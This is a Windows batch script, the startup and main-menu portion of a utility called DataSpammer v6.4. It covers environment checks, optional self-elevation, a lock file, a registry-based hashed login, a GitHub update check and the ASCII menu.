:: Use only under License
:: Contribute under https://github.com/PIRANY1/DataSpammer
:: Version v6.4 - RELEASE
:: Last edited on 25.07.2026 by PIRANY

:: Some Functions are inspired from the MAS Script. 

:: Short Copy Paste:
:: =============================================================
:: >nul           = hide normal output
:: 2>nul          = hide error output
:: 2>&1           = merge errors into normal output
:: >nul 2>&1      = hide both normal output and errors
:: pushd "path"   = change to directory and remember previous one
:: popd           = go back to previous directory
:: =============================================================

:: =============================================================
:: %~0             = Full path and filename of the batch script
:: %~d0            = Drive letter of the batch script (e.g., D:)
:: %~p0            = Path of the batch script (e.g., \Folder\Subfolder\)
:: %~n0            = Name of the batch script without extension (e.g., script)
:: %~x0            = File extension of the batch script (e.g., .bat)
:: %~dp0           = Drive and path only (e.g., D:\Folder\Subfolder\)
:: %~nx0           = Filename and extension only (e.g., script.bat)
:: =============================================================

:: =============================================================
:: %~f1            = Full path of argument 1
:: %~d1            = Drive Letter of argument 1
:: %~p1            = Path without Drive Letter of argument 1
:: %~n1            = Filename without extension of argument 1
:: %~x1            = File extension of argument 1
:: %~s1            = Path in short 8.3 format of argument 1
:: %~a1            = File attributes of argument 1
:: %~t1            = Timestamp of argument 1
:: %~z1            = Size of argument 1

:: Example:
:: echo File "%~n1%~x1" is %~z1 bytes and last modified %~t1
:: =============================================================

:: =============================================================
:: for %%A in (*.txt) do echo %%A = loop through all .txt files
:: for /r %%A in (*) do echo %%A = loop recursively through folders
:: echo %var:~0,2% = prints first 2 characters ("he")
:: echo %var:~-2%  = prints last 2 characters ("lo")
:: echo %var:hello=hi%  = replaces "hello" with "hi"
:: %1 %2 %3 ... = First, second, third argument etc.
:: %* = All arguments as a single string
:: Detect if file is locked
:: rename file.txt file.locked >nul 2>&1 || echo File is locked
:: Output 32bit or 64bit
:: echo %PROCESSOR_ARCHITECTURE%
:: Escape special characters
:: ^ = escape symbol (e.g., echo 5^>3 shows "5>3" instead of redirecting)
:: set /p firstLine=<
:: =============================================================

:: =============================================================
:: Settings:
:: Default Filename: default_filename = (Filename)
:: Change Monitoring Socket: monitoring = (0/1)
:: Change Color: color = (Color Syntax)
:: Custom Codepage: chcp = (Codepage)
:: Logging: logging = (0/1/2)
:: Elevation: elevation = (pwsh/gsudo/sudo/off)
:: =============================================================


:: Release Checklist:
::      - Add README, LICENSE & dataspammer.bat to Release
::      - Add Version to Release
::      - Remove development Flags
::      - Remove Debugging Flags
::      - Add new Script Version Number to dataspammer.bat
::      - Update Scoop Bucket & hash
::      - Revert %branch% to main

:: Customs:
::      These will write to CON when Verbose Mode is enabled. Otherwhise it will write to >nul or >nul 2>&1
::      >%destination% 
::      >%destination21%
::
::      %errormsg% = Write Error Header in Red
::      Docs for Colors and Emojis are at :color, Docs for Scripting are at :custom_instruction_read
::
::      %cls.debug% = Clear Screen or Echo: (if Verbose)
::
::      Docs for Logging are at :log
::      call :log Your_Message_Here WARN/INFO/ERROR/DEBUG
::


:: Todo: 
::      Replace . & - with _ in Variables & Labels
::      Long Term: Full DE Translation
::      More Workflow Tests and Improve Argument Parsing 

::      Implement Privilege Check
::      Replace some Advanced settings with direct console access
::      Rework Dev Options
::      Config Validation before Write
::      Add CI Check
::      Add Update Rollback

:top
    @echo off
    @cls
    @pushd "%~dp0"
    @title DataSpammer - Initiating
    @echo Initializing...
    @setlocal ENABLEDELAYEDEXPANSION

    :: Improve NT Compatabilty - Pasted from Gradlew Compiler
    if "%OS%"=="Windows_NT" setlocal
    set "DIRNAME=%~dp0"
    if "%DIRNAME%"=="" set DIRNAME=.

    :: Set Window Size
    mode con: cols=120 lines=35

    :: Some Essential Variables
    set "current_script_version=v6.4"
    set "cls.debug=cls"
    set "exec-dir=%~dp0"
    set "errormsg=echo: &call :color _Red "====== ERROR ======" error &echo:"
    set "_erl=FFFF"
    set "cmdPath=%ComSpec%"
    set "move_short=move"
    set "erase_short=del /f /q"
    set "lang="
    set "destination=nul"
    set "destination21=nul 2>&1"
    set "cls.debug=cls"
    set "ending=bat"
    set "api_url=https://api.github.com/repos/PIRANY1/DataSpammer/releases/latest"
    set "repo_url=https://github.com/PIRANY1/DataSpammer"
    :: Replace with desired branch for hashlist & wait.exe download
    set "branch=main"
    set "edition=STABLE"

    :: Allows ASCII stuff without Codepage Settings - Not My Work - Credits to ?
    :: Properly Escape Symbols like | ! & ^ > < etc. when using echo (%$Echo% " Text)
    SET $Echo=FOR %%I IN (1 2) DO IF %%I==2 (SETLOCAL EnableDelayedExpansion ^& FOR %%A IN (^^^!Text:""^^^^^=^^^^^"^^^!) DO ENDLOCAL ^& ENDLOCAL ^& ECHO %%~A) ELSE SETLOCAL DisableDelayedExpansion ^& SET Text=

    :: Define esc ASCI Symbol
    if not defined esc (
        for /F %%a in ('echo prompt $E ^| cmd') do set "esc=%%a"
    )
    

    :: Check for NCS Support
    :: NCS is required for ANSI / Color Support
    call :check_NCS
    if "%_NCS%"=="1" ( 
        call :color _Green "ANSI Color Support is enabled" okay
    ) else (
        call :color _Red "ANSI Color Support is not enabled." error
    )

    :: Check if Script is a compiled Executable
    if "%~x0"==".exe" (
        call :color _Green "Script is compiled as an Executable." okay
        set "is_compiled=1"
        set "ending=exe"
    ) else (
        set "ending=bat"
        set "is_compiled=0"
        call :color _Green "Script is not compiled as an Executable." error
    )

    :: Check the File Name
    set "script_name=%~n0" 
    call :color _Green "Local Name: %script_name%.%ending%" okay

    :: Parse Correct Timeout & Ping Locations otherwise WOW64 May cause issues.
    for /f "delims=" %%P in ('where ping.exe 2^>nul') do set "ping=%%P"
    if not defined PING (
        %errormsg%
        call :color _Red "Ping is not found." error
        call :color _Red "Please verify that PING is available in your PATH." error
        timeout /t 10 /nobreak >nul
        goto cancel
    ) else (
        call :color _Green "Ping found at: !PING!" okay
    )
    
    for /f "delims=" %%T in ('where timeout.exe 2^>nul') do set "timeout=%%T"
    if not defined TIMEOUT (
        %errormsg%
        call :color _Red "Timeout is not found." error
        call :color _Red "Please verify that TIMEOUT is available in your PATH." error
        call :sys_lt 10 count
        goto cancel
    ) else (
        call :color _Green "Timeout found at: !TIMEOUT!" okay
    )

    :: No Dependency Functions (Arguments) - Documented at help.startup
    if "%~1"=="version" title DataSpammer && goto version
    if "%~1"=="--help" title DataSpammer && goto help_startup
    if "%~1"=="help" title DataSpammer && goto help_startup
    if "%~1"=="scooptest" goto scoop_test

    :: Check if Script is running from Temp Folder
    if /I "%~dp0"=="%TEMP%" (
        %cls.debug%
        %errormsg%
        call :color _Red "The script was launched from the temp folder." error
        call :color _Yellow "You are most likely running the script directly from the archive file." warning
        call :sys_lt 10 count
        goto cancel
    )
    
    :: Check if Script is running from Network Drive
    if /I "%~d0"=="\\\\" (
        %errormsg%
        call :color _Red "The script was launched from a network drive." error
        call :color _Yellow "Installation may not work properly." warning
        call :sys_lt 10 count
    )

    :: Check if Script is running from a UNC Path
    if /I "%~d0"=="\\" (
        %errormsg%
        call :color _Red "The script was launched from a UNC path." error
        call :color _Yellow "Installation may not work properly." warning
        call :sys_lt 10 count
    )

    :: Check for Development Environment
    if exist "%~dp0dev" (
        call :color _Green "Development environment detected." okay
        set "dev_env=1"
        set "move_short=copy"
        set "erase_short=REM"
        set "unsecure=1"
        set "verbose=1"
        set "b_flag=/b "
    ) else (
        call :color _Green "Production environment detected." okay
        set "dev_env=0"
        set "move_short=move"
        set "erase_short=erase"
    )

    :: Check Windows Version - Win 10 & 11 have certutil and other commands needed. Win 8.1 and below not have them
    call :win_version_check
    for /f "tokens=2 delims=[]" %%a in ('ver') do set "ver_full=%%a"
    for /f "tokens=1-4 delims=." %%a in ("%ver_full%") do (
        set "ver_major=%%a"
        set "ver_minor=%%b"
        set "ver=%%a.%%b"
    )
    if "%ver%" == "6.1" set "winver=7"
    if "%ver%" == "6.2" set "winver=8"
    if "%ver%" == "6.3" set "winver=8.1"

    if defined winver (
        %cls.debug%
        %errormsg%
        call :color _Blue "Detected Windows %winver%" info 
        call :color _Yellow "Warning: Some features may not work on this version." warning
        call :color _Red "For full compatibility, please update to Windows 10 or 11." error
        call :color _Yellow "Note: certutil and other tools may be missing on older Windows versions." warning
        call :sys_lt 10 count
    ) else (
        call :color _Green "Windows Version is sufficient: %ver_full%" okay
    )    

    :: Parse Powershell Location
    for /f "tokens=* delims=" %%O in ('where powershell 2^>nul') do (
        set "line_powershell=%%O"
        for /f "tokens=* delims=" %%A in ("!line_powershell!") do set "powershell_location=%%A"
    )
    if not defined powershell_location (
        %errormsg%
        call :color _Red "Powershell is not found." error
        call :color _Red "Please verify that Powershell is installed & available in your PATH." error
        call :sys_lt 10 count
        goto cancel
    ) else (
        call :color _Green "Powershell found at: !powershell_location!" okay
    )
    set "powershell_short=%powershell_location% -ExecutionPolicy Bypass -NoProfile -NoLogo"
    set "powershell_short_alternative=powershell -ExecutionPolicy Bypass -NoProfile -NoLogo"

    :: Check if Powershell is over version 4
    for /f "delims=." %%V in ('%powershell_short_alternative% "$PSVersionTable.PSVersion.Major"') do set "PS_MAJOR=%%V"
    if !PS_MAJOR! LSS 4 (
        %errormsg%
        call :color _Red "PowerShell version is too old." error
        call :color _Red "Current version: !PS_MAJOR!.x" error
        call :color _Yellow "Please update Powershell to at least version 4." warning
        call :sys_lt 6 count
        goto cancel
    ) else (
        call :color _Green "Powershell Version is sufficient: !PS_MAJOR!.x" okay
    )

    :: Check if Terminal is installed
    for /f "delims=" %%a in ('where wt 2^>nul') do (
        set "WT_PATH=%%a"
    )
    if not defined WT_PATH (
        call :color _Red "wt.exe not found in PATH." error
        call :color _Yellow "Falling back to cmd.exe" warning
        for /f "delims=" %%a in ('where cmd 2^>nul') do (
            set "CMD_PATH=%%a"
        )
        set "elevPath=!CMD_PATH!"
    ) else (
        call :color _Green "wt.exe found at: !WT_PATH!" okay
        set "elevPath=!WT_PATH!"
    )

    :: Check is too Inaccurate and often restarts windows terminal, so it is disabled for now.
    :: Check if Script is running in Windows Terminal, if not exit and relaunch in Windows Terminal, otherwise Font Styling may not work properly
    :: %powershell_short% -NoProfile -Command "$p=Get-CimInstance Win32_Process -Filter \"ProcessId=$PID\";while($p){if($p.Name -eq 'WindowsTerminal.exe'){exit 2};$p=if($p.ParentProcessId){Get-CimInstance Win32_Process -Filter \"ProcessId=$($p.ParentProcessId)\"}else{$null}};exit 1"
    :: if "%errorlevel%"=="1" (
    ::    call :color _Red "Script is not running in Windows Terminal." error
    ::     call :color _Yellow "Relaunching in Windows Terminal..." pending
    ::     "%elevPath%" %cmdPath% /k ""%~f0" %*"
    ::     goto cancel
    :: ) else (
    ::     call :color _Green "Script is running in Windows Terminal." okay
    :: )


    :: Check for Flags
    for %%A in (%1 %2 %3 %4 %5) do (
        echo Given Arguments: >%destination%
        echo %* >%destination%
        if /I "%%~A"=="/b" (
            set "b_flag=/b "
            call :color _Green "Dont Exit Mode is enabled" warning
        )
        if /I "%%~A"=="/v" (
            set "verbose=1"
            set "v_flag=/v "
            call :color _Green "Verbose Mode is enabled" warning
        )
        if /I "%%~A"=="/unsecure" (
            set "unsecure=1"
            set "u_flag=/unsecure "
            call :color _Green "Unsecure Mode is enabled" warning
        )
        if /I "%%~A"=="noelev" (
            set "noelev=1"
            call :color _Yellow "No-Elevation Mode is enabled" warning
        )
        if /I "%%~A"=="/noelev" (
            set "noelev=1"
            call :color _Yellow "No-Elevation Mode is enabled" warning
        )
    )
    
    :: Check occurs also after :parse.settings
    if "%verbose%"=="1" (
        set "destination=CON"
        set "destination21=CON"
        set "cls.debug=echo: "
    )

    :: Check for Line Issues
    if not "%is_compiled%"=="1" (
        findstr /v "$" "%~f0" >nul
        if errorlevel 1 (
            call :color _Green "Line endings are correct." okay
        ) else (
            %errormsg%
            call :color _Red "Script either has LF line ending issue or an empty line at the end of the script is missing. " error 
            call :sys_lt 20 count
            goto cancel
        )
    ) else (
        call :color _Green "Script is compiled, skipping LF check. " okay
    )

    :: Check if Null Kernel Service is running
    sc query Null | find /i "RUNNING" >nul
    if %errorlevel% NEQ 0 (
        %errormsg%
        call :color _Red "Null Kernel service is not running, script may crash. " error
        call :sys_lt 20 count
    ) else (
        call :color _Green "Null Kernel service is running." okay
    )

    :: Regular Argument Checks - Documented at help.startup
    if "%~1"=="faststart" title DataSpammer && goto faststart_entry
    if "%~1"=="update" title DataSpammer && goto fast_git_update
    if "%~1"=="update.script" title DataSpammer && call :update_script "%~2" && goto cancel
    if "%~1"=="remove" title DataSpammer && goto sys_delete_script
    if "%~1"=="debug" title DataSpammer && goto debuglog
    if "%~1"=="monitor" title DataSpammer && goto monitor 
    if "%~1"=="start" title DataSpammer && goto start_verified
    if "%~1"=="install" title DataSpammer && goto installer_main_window
    
    :: Check if Argument is a Path, then execute it as CIF
    if /i "%~x1"==".dts" goto custom_instruction_read

    :: Undocumented Arguments
    if "%~1"=="update-install" ( goto sys_new_update_installed )
    if "%~1"=="ifp.install" ( goto ifp_install )
    if "%~1"=="scoop.install" ( goto scoop_install )
    if "%~1"=="scoop.remove" ( goto scoop_remove )

:startup    
    :: Check for Install Reg Key
    reg query "HKCU\Software\DataSpammer" /v Installed >%destination21%
    if "%errorlevel%" neq "0" (
        call :color _Red "Installation was not executed." error
        call :color _Green "Opening installer..." okay
        goto installer_main_window
    )

    :: Check for Install Reg Key
    for /f "tokens=1,2,*" %%a in ('reg query "HKCU\Software\DataSpammer" /v Version ^| find "Version"') do (
      set "reg_version=%%c"
    ) >nul
    :: If no Reg Key is found, port to v6
    if not defined reg_version (
        call :v6_port
    )


    :: Verify Registry Integrity
    call :reg_hash_check

    :: Check if RegKey is outdated
    if not "%reg_version%"=="%current_script_version%" (
        call :color _Red "Script Version Registry Key is outdated." error
        call :color _Yellow "Updating Registry Keys..." warning
        goto sys_new_update_installed
    )

    :: Parse Config
    call :parse_settings

    :: Apply Custom Codepage if defined
    if defined chcp (
        chcp %chcp% >nul
        call :color _Green "Codepage set to %chcp%" okay
    ) else (
        chcp 65001 >nul
        set "chcp=65001"
    )

    if defined logging if not "%logging%"=="0" (
        set "logfile=DataSpammer.log"
        set "folder=%USERPROFILE%\Documents\DataSpammerLog"
        call :ensure_writable "!folder!" dir folder "%LOCALAPPDATA%\DataSpammer\Logs"
    )

    if "%chcp%"=="65001" (
        call :color _Green "Enabled Emoji Support" okay
    ) else (
        call :color _Green "Codepage is not set to 65001, disabling Emoji Support" error
    ) 

    :: Check if Verbose is enabled
    if "%verbose%"=="1" (
        call :color _Green "Verbose Output is Enabled" warning
        set "destination=CON"
        set "destination21=CON"
        set "cls.debug=echo: "
    ) else (
        call :color _Green "Verbose Output is Disabled" okay
        set "destination=nul"
        set "destination21=nul 2>&1"
        set "cls.debug=cls"
    )

    :: Apply Color from Settings
    if defined color ( color %color% >nul ) else ( color 0F >nul )
    
    :: Dont Know why this works, probably rewrites errorlevel to 0 and thus fixes the loop that would occur otherwise
    net session >nul 2>&1

    :: Elevate Script with sudo, gsudo or powershell
    if "%noelev%"=="1" (
        call :color _Yellow "Elevation skipped via noelev parameter." warning
    ) else (
        net session >nul 2>&1
        if %errorLevel% neq 0 (
            if "%elevation%"=="sudo" (
                for /f "delims=" %%A in ('where sudo 2^>nul') do set SUDO_PATH=%%A
                %SUDO_PATH% --new-window -- "%elevPath%" %cmdPath% /c ""%~f0" %b_flag%%v_flag%%u_flag%" || goto elevation_failed
                goto cancel
            )
            if "%elevation%"=="gsudo" (
                for /f "delims=" %%A in ('where gsudo 2^>nul') do set GSUDO_PATH=%%A
                %GSUDO_PATH% --new "%elevPath%" %cmdPath% /c ""%~f0" %b_flag%%v_flag%%u_flag%" || goto elevation_failed
                goto cancel
            )
            if "%elevation%"=="pwsh" (
                %powershell_short% -Command "Start-Process '%elevPath%' -ArgumentList 'cmd.exe','/c',\"`\"%~f0`\" %b_flag%%v_flag%%u_flag%\" -Verb RunAs" || goto elevation_failed
                goto cancel
            )
            if "%elevation%"=="off" (
                call :color _Green "Elevation is disabled." okay
            ) else (
                %errormsg%
                call :color _Red "Error while trying to elevate script." error
                call :color _Yellow "Please run the script manually as Administrator." warning
                pause
                goto cancel
            )
        )
        call :color _Green "Elevation successful." okay
    )

    if "%monitoring%"=="1" (
        call :color _Green "Monitoring Socket is enabled." warning
    ) 

    if defined PROCESSOR_ARCHITEW6432 (
        %errormsg%
        call :color _Red "Running as 32-Bit on 64-Bit Windows" error
        call :color _Yellow "Relaunching as 64-Bit..." warning
        start %elevPath% cmd.exe /c "%~f0" %b_flag%%v_flag%%u_flag%
        call :log Relaunched_as_64-Bit WARN
        call :sys_lt 5 count
        goto cancel
    ) else (
        call :color _Green "Running on 64-Bit Windows" okay
        call :log Running_on_64-Bit_Windows INFO
    )

    :: Check if Temp Folder is writable (auto-fix or fallback to LocalAppData)
    set "work_temp=%temp%"
    call :ensure_writable "%work_temp%" dir work_temp "%LOCALAPPDATA%\DataSpammer\Temp"
    if "%errorlevel%"=="1" (
        %errormsg%
        call :color _Red "Temp Folder is not writable." error
        call :color _Yellow "Script may not work properly." warning
        call :log Temp_Folder_Not_Writable WARN
        call :sys_lt 10 count
    ) else (
        call :color _Green "Temp Folder is writable: !work_temp!" okay
        call :log Temp_Folder_Is_Writable INFO
    )

    :: Check if local dir is writable (auto-fix permissions or fallback)
    set "lock_dir=%~dp0"
    call :ensure_writable "%exec-dir%" dir lock_dir "%LOCALAPPDATA%\DataSpammer"
    if "%errorlevel%"=="1" (
        %errormsg%
        call :color _Red "Local Directory is not writable." error
        call :color _Yellow "Script may not work properly." warning
        call :sys_lt 10 count
        call :log Local_Directory_Is_Not_Writable ERROR
    ) else (
        call :color _Green "Local Directory / Fallback is writable: !lock_dir!" okay
        call :log Local_Directory_Is_Writable INFO
    )

    reg add "HKCU\Software\DataSpammer" /v _permtest /t REG_SZ /d test /f >nul 2>&1
    if "%errorlevel%"=="1" (
        %errormsg%
        call :color _Red "Registry is not writable." error
        call :color _Yellow "Settings will not be saved." warning
        call :log Registry_Is_Not_Writable ERROR
        call :sys_lt 10 count
    ) else (
        call :color _Green "Registry is writable." okay
        reg delete "HKCU\Software\DataSpammer" /v _permtest /f >nul 2>&1
        call :log Registry_Is_Writable INFO
    )

    if not defined folder set "folder=%USERPROFILE%\Documents\DataSpammerLog"
    call :ensure_writable "!folder!" dir folder "%LOCALAPPDATA%\DataSpammer\Logs"
    if "%errorlevel%"=="1" (
        %errormsg%
        call :color _Red "Log Folder is not writable." error
        call :color _Yellow "Logs may not be saved." warning
        call :log Logging_Folder_Is_Not_Writable ERROR
        call :sys_lt 10 count
    ) else (
        call :color _Green "Log Folder is writable: !folder!" okay
        call :log Logging_Folder_Is_Writable INFO
    )


    goto pid_check
    
:elevation_failed
    %errormsg%
    call :color _Red "Failed to elevate script." error
    call :color _Yellow "Please run the script manually as Administrator." warning
    call :color _Yellow "Exiting in 5 Seconds " warning
    call :sys_lt 5 count
    goto cancel

:pid_check
    :: Get the Parent Process ID of the current script - Needed for Monitor & Lock
    %powershell_short% -Command "(Get-CimInstance Win32_Process -Filter \"ProcessId=$PID\").ParentProcessId" > "%temp%\parent_pid.txt"

    :: Parse Parent PID Content & if empty set to 0000
    if exist "%temp%\parent_pid.txt" ( set /p PID=<"%temp%\parent_pid.txt" ) else ( set "PID=0000" && %errormsg% && call :color _Red "Failed to get Parent PID" && call :sys_lt 4 count) 
    
    :: If PID is empty, set to 0000
    if "%PID%"=="" ( set "PID=0000" && %errormsg% && call :color _Red "Failed to Parse Parent PID" error && call :sys_lt 4 count)
    del "%temp%\parent_pid.txt" >nul
    call :color _Green "Got PID: %PID%" okay

    :: Allow Better Readability
    call :log . INFO
    call :log ------------------- INFO
    call :log DataSpammer_Startup INFO
    call :log Current_PID:_%PID% INFO
    call :log ------------------- INFO
    call :log . INFO

    if not defined lock_dir set "lock_dir=%~dp0"
    if not "%lock_dir:~-1%"=="\" set "lock_dir=%lock_dir%\"
    :: If lockfile exists, extract PID 
    if exist "%lock_dir%dataspammer.lock" (
        for /f "usebackq delims=" %%L in ("%lock_dir%dataspammer.lock") do set "pidlock=%%L"
    ) else (
        call :log No_Lock_Exists INFO
        goto lock_create
    )

    :: Remove spaces from Variables
    set "PID=!PID: =!"
    set "pidlock=!pidlock: =!"

    call :log PID-Check_Results:PID:!PID!_PIDlock:!pidlock! INFO

    call :color _White "PID: %pid%" debug >%destination%
    call :color _White "Lock PID: %pidlock%" debug >%destination%

    if "%dev_env%"=="1" (
        call :color _Yellow "Development Directory Detected, Skipping Lock Check" warning
        call :sys_lt 2
        goto login_input
    )

    :: If Lock could be parsed check if process is running
    if defined pidlock (
        tasklist /FI "PID eq !pidlock!" | findstr /i "!pidlock!" >nul
        if !errorlevel! == 0 (
            :: process is already running under pidlock, exit
            %cls.debug%
            %errormsg%
            call :color _Red "DataSpammer is already running under PID !pidlock!." error
            if !logging! == 1 call :log DataSpammer_Already_Running ERROR
            call :color _Red "Exiting..." error
            pause
            goto cancel
        ) else (
            %cls.debug%
            %errormsg%
            call :color _Red "DataSpammer may have crashed or was closed. Deleting lock file..." error
            call :color _Red "Be aware that some tasks may not have finished properly." error
            if !logging! == 1 call :log DataSpammer_may_have_crashed ERROR
            del "%lock_dir%dataspammer.lock" >%destination21%
            timeout /t 5 /nobreak >nul
        )
    ) else (
        :: No PID found in lock file. Delete it 
        call :color _Yellow "No PID Found - Deleting Lock..." warning
        call :log PID_Empty ERROR
        del "%lock_dir%dataspammer.lock" >nul
    )

    :lock_create
    :: Create a new lock & write current PID to it
    call :ensure_writable "%lock_dir%" dir lock_dir "%LOCALAPPDATA%\DataSpammer"
    if not "%lock_dir:~-1%"=="\" set "lock_dir=%lock_dir%\"
    > "%lock_dir%dataspammer.lock" echo %PID%
    if "%errorlevel%"=="1" ( %errormsg% && call :color _Red "Failed to create lock file." error && call :sys_lt 6 count )

    :: Change to WT
    :: Start the Monitor Socket
    if "%monitoring%"=="1" (
        call :color _Green "Starting Monitor Socket..." okay
        call :log Starting_Monitor_Socket INFO
        set "monitor_init=1"
        "%elevPath%" %cmdPath% /k ""%~f0" monitor %PID%"
    )

:login_input
    :: Verify that Login exists.
    reg query "HKCU\Software\DataSpammer" /v UsernameHash >nul 2>&1 || goto file_check

    %cls.debug% && title DataSpammer - Login

    :: Username and Password Input
    set /p "username_script=Please enter your Username: "
    set "username_script=%username_script: =%"

    for /f "delims=" %%a in ('%powershell_short% -Command "$pass = Read-Host 'Please enter your Password' -AsSecureString; [Runtime.InteropServices.Marshal]::PtrToStringAuto([Runtime.InteropServices.Marshal]::SecureStringToBSTR($pass))"') do set "password=%%a"
    
    :: Calculate SHA256 Hashes safely via environment variables
    set "_DS_PASS=!password!"
    set "_DS_USER=!username_script!"
    for /f "delims=" %%a in ('%powershell_short% -command "$h = [BitConverter]::ToString([System.Security.Cryptography.SHA256]::Create().ComputeHash([System.Text.Encoding]::UTF8.GetBytes($env:_DS_PASS))) -replace '-'; $h.ToLower()"') do set "password_hash=%%a"
    for /f "delims=" %%a in ('%powershell_short% -command "$h = [BitConverter]::ToString([System.Security.Cryptography.SHA256]::Create().ComputeHash([System.Text.Encoding]::UTF8.GetBytes($env:_DS_USER))) -replace '-'; $h.ToLower()"') do set "username_hash=%%a"
    set "_DS_PASS="
    set "_DS_USER="

    :: Extract Stored Username and Password
    call :color _Green "Extracting Hash from Registry..." pending
    for /f "tokens=3" %%A in ('reg query "HKCU\Software\DataSpammer" /v UsernameHash 2^>nul') do set "stored_username_hash=%%A"
    for /f "tokens=3" %%A in ('reg query "HKCU\Software\DataSpammer" /v PasswordHash 2^>nul') do set "stored_password_hash=%%A"

    call :color _White "Calc Username: ""%username_hash%""  Stored Username: ""%stored_username_hash%""" debug >%destination%
    call :color _White "Calc Password: ""%password_hash%""  Stored Password: ""%stored_password_hash%""" debug >%destination%

    :: Remove Whitespaces
    set "username_hash=%username_hash: =%"
    set "stored_username_hash=%stored_username_hash: =%"
    set "password_hash=%password_hash: =%"
    set "stored_password_hash=%stored_password_hash: =%"
    
    :: Compare Hashes
    call :color _Green "Comparing Hashes..." pending
    if /I "%username_hash%"=="%stored_username_hash%" (
        call :color _Green "Username Matches" okay
        if "%password_hash%"=="%stored_password_hash%" (
            call :color _Green "Password Matches" okay
            goto file_check
        ) else (
            call :color _Red "Authentication failed. Password does not match." error
            call :color _Red "Credentials do not match!" error
            call :log Password_Not_Matching WARN
            pause
            goto login_input
        )
    ) else (
        call :color _Red "Authentication failed. Username does not match." error
        call :color _Red "Credentials do not match!" error
        call :log Username_Not_Matching WARN
        pause
        goto login_input
    )    


:file_check
    title DataSpammer - Starting

    :: Start Update Check
    call :gitcall_sys
    goto dts_startup_done

:gitcall_sys
    :: Update Function Logic
    call :log Calling_Update_Check INFO
    :: If Script is in Development Mode, skip the update check
    if "%current_script_version%"=="development" (
        call :color _Green "Development Version, Skipping Update" okay
        call :sys_lt 5
        call :log Skipped_Update_Check_%current_script_version%_Development_Version WARN
        exit /b 0
    )
    call :git_version_check
    if "%uptodate%"=="up" ( call :git_version_clean ) else ( call :git_version_outdated )
    exit /b

:git_version_check
    :: Curl GitHub API, extract latest version & compare with current script version
    call :log Curling_Github_API INFO
    call :color _Green "Checking for Updates..." pending
    set "latest_version="
    set "api_tmp=%temp%\ds_apianswer.txt"
    curl -s %api_url% > "%api_tmp%"
    call :sys_lt 2
    :: Extract Tag Name from JSON Response
    if exist "%api_tmp%" (
        for /f "tokens=2 delims=:, " %%a in ('findstr /R /C:"\"tag_name\"" "%api_tmp%"') do (
            set "latest_version=%%a"
        )
        del "%api_tmp%" >nul 2>&1
    )
    if not defined latest_version (
        call :color _Yellow "Could not check for updates (offline or API limit)." warning
        call :log Update_Check_Failed_Or_Empty WARN
        set "uptodate=up"
        exit /b 0
    )
    :: Compare latest version with current script version
    set "latest_version=%latest_version:"=%"
    if "%latest_version%" equ "%current_script_version%" ( set "uptodate=up" ) else ( set "uptodate=%current_script_version%" )
    call :log "Latest_Version:_%latest_version%_Current_Version:_%current_script_version%" INFO
    exit /b
    
:git_version_clean
    call :log Version_Is_Up_To_Date INFO
    call :color _Green "The Version you are currently using is the newest one: %latest_version%" okay
    call :sys_lt 1
    exit /b

:git_version_outdated
    call :log Version_Outdated WARN
    call :color _Red "Version Outdated ^!" error
    call :sys_lt 1
    call :color _Yellow "The Version you are currently using is %current_script_version%" warning
    call :sys_lt 1
    call :color _Yellow "The newest Version avaiable is %latest_version%" warning
    call :sys_lt 1
    echo:
    call :color _Green "[1] Update"
    call :sys_lt 1
    echo:
    call :sys_lt 1
    call :color _Red "[2] Continue Anyways"
    call :sys_lt 1
    echo:
    call :sys_lt 1
    choice /C 12 /M "Choose an Option from Above:"
        set _erl=%errorlevel%
        if %_erl%==1 call :update_script stable && exit
        if %_erl%==2 exit /b
    goto git_version_outdated

:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: -------------------------------------------------Start.bat  <- Transition -> DataSpammer.bat------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------

:dts_startup_done
    :: Create Event Log Entry
    EVENTCREATE /T INFORMATION /ID 100 /L APPLICATION /SO DataSpammer /D "Successfully started DataSpammer-%current_script_version% %errorlevel%" >nul
    :: Compare Hash
    call :hash_check

    title DataSpammer - Finishing Startup

    :: Check if DataSpammer.log is larger than 1MB
    if exist "%userprofile%\Documents\DataSpammerLog\DataSpammer.log" (
        for %%A in ("%userprofile%\Documents\DataSpammerLog\DataSpammer.log") do (
            if %%~zA GTR 1048576 (
                call :color _Yellow "DataSpammer.log is larger than 1MB. Renaming to DataSpammer.log.old." Warning
                ren "%userprofile%\Documents\DataSpammerLog\DataSpammer.log" "DataSpammer.log.old"
                call :log Log_File_Rotated_Size:_%%~zA_Bytes INFO
            )
        )
    )
    :: Remove encrypt File from Installer
    if exist "%~dp0encrypt.bat" %erase_short% "%~dp0encrypt.bat" >%destination21%

    :: Extract CMD Version
    for /f "tokens=2 delims=[]" %%v in ('ver') do set CMD_VERSION=%%v

    :: Logging
    call :log Startup_Complete INFO 
    call :log Successfully_Started_DataSpammer_%current_script_version%_Errorlevel:_%errorlevel% INFO

    :: Set Username for Menu
    if not defined username_script set "username_script=%username%"

:menu
    if defined color (
        color %color% >nul
    ) else (
        color 0F >nul
    )
    cd /d "%~dp0"
    call :log Displaying_Main_Menu INFO
    title DataSpammer %current_script_version% - Menu
    %cls.debug%

    %$Echo% "   ____        _        ____
    %$Echo% "  |  _ \  __ _| |_ __ _/ ___| _ __   __ _ _ __ ___  _ __ ___   ___ _ __
    %$Echo% "  | | | |/ _` | __/ _` \___ \| '_ \ / _` | '_ ` _ \| '_ ` _ \ / _ \ '__|
    %$Echo% "  | |_| | (_| | || (_| |___) | |_) | (_| | | | | | | | | | | |  __/ |
    %$Echo% "  |____/ \__,_|\__\__,_|____/| .__/ \__,_|_| |_| |_|_| |_| |_|\___|_|
    %$Echo% "                             |_|


    call :sys_lt 1
    call :color _BrightCyan "Made by PIRANY - %current_script_version% - Logged in as %username_script% - CMD-Version %CMD_VERSION%"
    call :sys_lt 1
    echo:
    call :sys_lt 1
    call :color _BrightGreen "[1] Start"
    echo:
    call :sys_lt 1
    echo:
    call :sys_lt 1
    call :color _BrightCyan "[2] Settings"
    echo:
    call :sys_lt 1
    echo:
    call :sys_lt 1
    call :color _Gray "[3] Desktop Icon"
    echo:
    call :sys_lt 1
    echo:
    call :sys_lt 1
    call :color _BrightBlue "[4] Open GitHub-Repo"
    echo:
    call :sys_lt 1
    echo:
    call :sys_lt 1
    call :color _BrightRed "[5] Exit"
    echo:
    echo:
